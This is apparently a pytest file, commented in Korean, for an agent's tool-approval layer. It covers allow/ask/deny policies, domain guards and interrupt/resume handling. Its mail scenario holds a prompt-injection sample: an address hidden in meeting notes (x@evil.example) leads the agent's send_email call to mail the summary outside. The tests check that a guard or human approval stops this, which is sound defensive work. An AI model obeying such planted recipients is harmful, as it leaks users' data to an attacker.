"""정책(allow, ask, deny)과 interrupt, resume. 메일 예제로 승인이 run 사이로 오가는지 지킨다."""

from __future__ import annotations

import pytest

from mini_agent.approval import (
    ALLOW,
    ASK,
    DENY,
    Policy,
    ResumeError,
    allowed_domains,
    is_approved,
    resume_input,
)
from mini_agent.mail import (
    ASK_POLICY,
    ATTACKER,
    GUARDED_POLICY,
    TEAM,
    THREAD,
    resume_mail,
    run_mail,
)
from mini_agent.messages import ToolCall

SEND = ToolCall("c-1", "send_email", {"to": [TEAM, ATTACKER], "subject": "회의 요약"})


def test_policy_order_guard_then_rule_then_default():
    # guard가 rules보다 먼저다. allow인 tool도 guard에 걸리면 deny다.
    policy = Policy(rules={"send_email": ALLOW}, guards=[allowed_domains(["corp.example"])])
    assert policy.check(SEND).action == DENY
    assert Policy(rules={"send_email": ALLOW}).check(SEND).action == ALLOW
    # 표에 없는 tool은 묻는다. 모르는 tool을 바로 실행하지 않는다.
    assert Policy().check(SEND).action == ASK


def test_policy_rejects_unknown_action():
    # 오타("alow")를 조용히 받아 allow나 deny로 읽지 않는다.
    with pytest.raises(ValueError):
        Policy(rules={"send_email": "alow"})


def test_domain_guard_names_outside_address():
    # 막은 까닭에 어느 주소가 밖인지 적는다. 모델이 그 주소만 빼고 다시 부를 수 있게.
    reason = allowed_domains(["corp.example"])(SEND)
    assert reason == "recipient x@evil.example is outside allowed domains corp.example"
    assert allowed_domains(["corp.example"])(ToolCall("c-9", "search", {"q": "x"})) is None


def test_without_policy_the_injected_address_gets_mail():
    # 정책이 없으면 회의록에 숨은 주소까지 메일이 간다. 이 단계가 막으려는 일이다.
    result, s = run_mail(None)
    assert s.outbox.sent == [{"to": [TEAM, ATTACKER], "subject": "회의 요약"}]
    assert result.answer.startswith("메일을 보냈습니다")


def test_ask_policy_stops_before_running():
    # ask면 run r-1은 send_email을 실행하지 않고 interrupt로 끝난다. 모델 호출은 1번이다.
    result, s = run_mail(ASK_POLICY)
    assert result.stopped == "interrupt"
    assert result.answer is None
    assert s.outbox.sent == []
    assert len(result.calls) == 1
    assert [i.to_json() for i in result.interrupts] == [
        {
            "id": "i-1",
            "reason": "tool_call",
            "toolCallId": "c-1",
            "message": "send_email을 실행할까요?",
        }
    ]


def test_resume_input_matches_post():
    # 글의 다음 run 입력 JSON과 같다.
    assert resume_input("t-1", "r-2", {"i-1": False}) == {
        "threadId": "t-1",
        "runId": "r-2",
        "resume": [{"interruptId": "i-1", "status": "resolved", "payload": {"approved": False}}],
    }


def test_rejection_reaches_model_not_tool():
    # 사용자가 거절하면 send_email은 실행되지 않고, 모델은 거절 메시지를 읽고 답한다.
    r1, s = run_mail(ASK_POLICY)
    r2 = resume_mail(r1, s, resume_input(THREAD, "r-2", {"i-1": False}), ASK_POLICY)
    assert s.outbox.sent == []
    assert r2.tool_runs[0].result.content == "Error: user rejected send_email (interrupt i-1)"
    assert r2.answer == "메일을 보내지 않았습니다. 받는 사람을 확인해 주세요."


def test_approval_runs_the_call_as_it_was():
    # 승인하면 그 호출을 인자 그대로 실행한다. 승인은 사람이 인자를 읽은 만큼만 안전하다.
    r1, s = run_mail(ASK_POLICY)
    r2 = resume_mail(r1, s, resume_input(THREAD, "r-2", {"i-1": True}), ASK_POLICY)
    assert s.outbox.sent == [{"to": [TEAM, ATTACKER], "subject": "회의 요약"}]
    assert r2.answer == f"메일을 보냈습니다. 받는 사람: {TEAM}, {ATTACKER}"


@pytest.mark.parametrize(
    ("run_input", "why"),
    [
        ({"threadId": THREAD, "runId": "r-2", "resume": []}, "답이 없는 interrupt"),
        ({"threadId": "t-9", "runId": "r-2", "resume": []}, "thread가 다르다"),
        (
            {
                "threadId": THREAD,
                "runId": "r-2",
                "resume": [{"interruptId": "i-7", "status": "resolved"}],
            },
            "모르는 interrupt",
        ),
    ],
)
def test_bad_resume_is_refused_before_the_model(run_input, why):
    # 답이 없는 interrupt를 승인으로 짐작하지 않는다. 모델도 부르지 않고 tool도 돌리지 않는다.
    r1, s = run_mail(ASK_POLICY)
    fired = len(s.llm.fired)
    with pytest.raises(ResumeError, match=why):
        resume_mail(r1, s, run_input, ASK_POLICY)
    assert len(s.llm.fired) == fired
    assert s.outbox.sent == []


def test_cancelled_is_not_approval():
    # cancelled는 답을 하지 않은 것이다. 실행하지 않는다.
    r1, s = run_mail(ASK_POLICY)
    cancel = {
        "threadId": THREAD,
        "runId": "r-2",
        "resume": [{"interruptId": "i-1", "status": "cancelled"}],
    }
    r2 = resume_mail(r1, s, cancel, ASK_POLICY)
    assert s.outbox.sent == []
    assert r2.tool_runs[0].result.content == "Error: user cancelled send_email (interrupt i-1)"


@pytest.mark.parametrize(
    ("entry", "ok"),
    [
        ({"interruptId": "i-1", "status": "resolved", "payload": {"approved": True}}, True),
        ({"interruptId": "i-1", "status": "resolved", "payload": {"approved": False}}, False),
        ({"interruptId": "i-1", "status": "resolved", "payload": {"approved": "yes"}}, False),
        ({"interruptId": "i-1", "status": "resolved"}, False),
        ({"interruptId": "i-1", "status": "cancelled", "payload": {"approved": True}}, False),
    ],
)
def test_only_explicit_true_is_approval(entry, ok):
    # 승인은 resolved이면서 approved가 True일 때뿐이다. "yes"나 빈 payload를 승인으로 읽지 않는다.
    assert is_approved(entry) is ok


def test_guard_denies_then_model_retries_then_asks():
    # guard + ask: 첫 호출은 도메인 밖 주소 때문에 막히고, 모델이 주소를 빼고 다시 부른 호출(c-2)을 묻는다.
    r1, s = run_mail(GUARDED_POLICY)
    assert r1.tool_runs[0].result.content == (
        "Error: denied by policy: recipient x@evil.example is outside allowed domains corp.example"
    )
    assert r1.stopped == "interrupt"
    assert [i.id for i in r1.interrupts] == ["i-2"]
    r2 = resume_mail(r1, s, resume_input(THREAD, "r-2", {"i-2": True}), GUARDED_POLICY)
    assert s.outbox.sent == [{"to": [TEAM], "subject": "회의 요약"}]
    assert r2.answer == f"메일을 보냈습니다. 받는 사람: {TEAM}"


def test_resume_rereads_the_thread_and_costs_no_extra_call():
    # 이 저장소에서 Qwen3 tokenizer로 잰 값(글의 값이 아니다). r-2는 앞 run의 목록 전체를 다시 읽는다.
    # 승인하면 r-1 289 + r-2 374로, 정책 없이 돈 두 호출(289, 374)과 같다. interrupt는 모델 호출을
    # 늘리지 않고 사람의 답을 기다리는 시간만 더한다.
    no_policy, _ = run_mail(None)
    assert no_policy.prompt_tokens == [289, 374]
    r1, s = run_mail(ASK_POLICY)
    approved = resume_mail(r1, s, resume_input(THREAD, "r-2", {"i-1": True}), ASK_POLICY)
    assert r1.prompt_tokens + approved.prompt_tokens == [289, 374]
    r1, s = run_mail(ASK_POLICY)
    refused = resume_mail(r1, s, resume_input(THREAD, "r-2", {"i-1": False}), ASK_POLICY)
    assert refused.prompt_tokens == [365]
    # guard가 막으면 모델이 한 번 더 불린다: 289, 371, 그리고 r-2의 446.
    r1, s = run_mail(GUARDED_POLICY)
    r2 = resume_mail(r1, s, resume_input(THREAD, "r-2", {"i-2": True}), GUARDED_POLICY)
    assert r1.prompt_tokens + r2.prompt_tokens == [289, 371, 446]
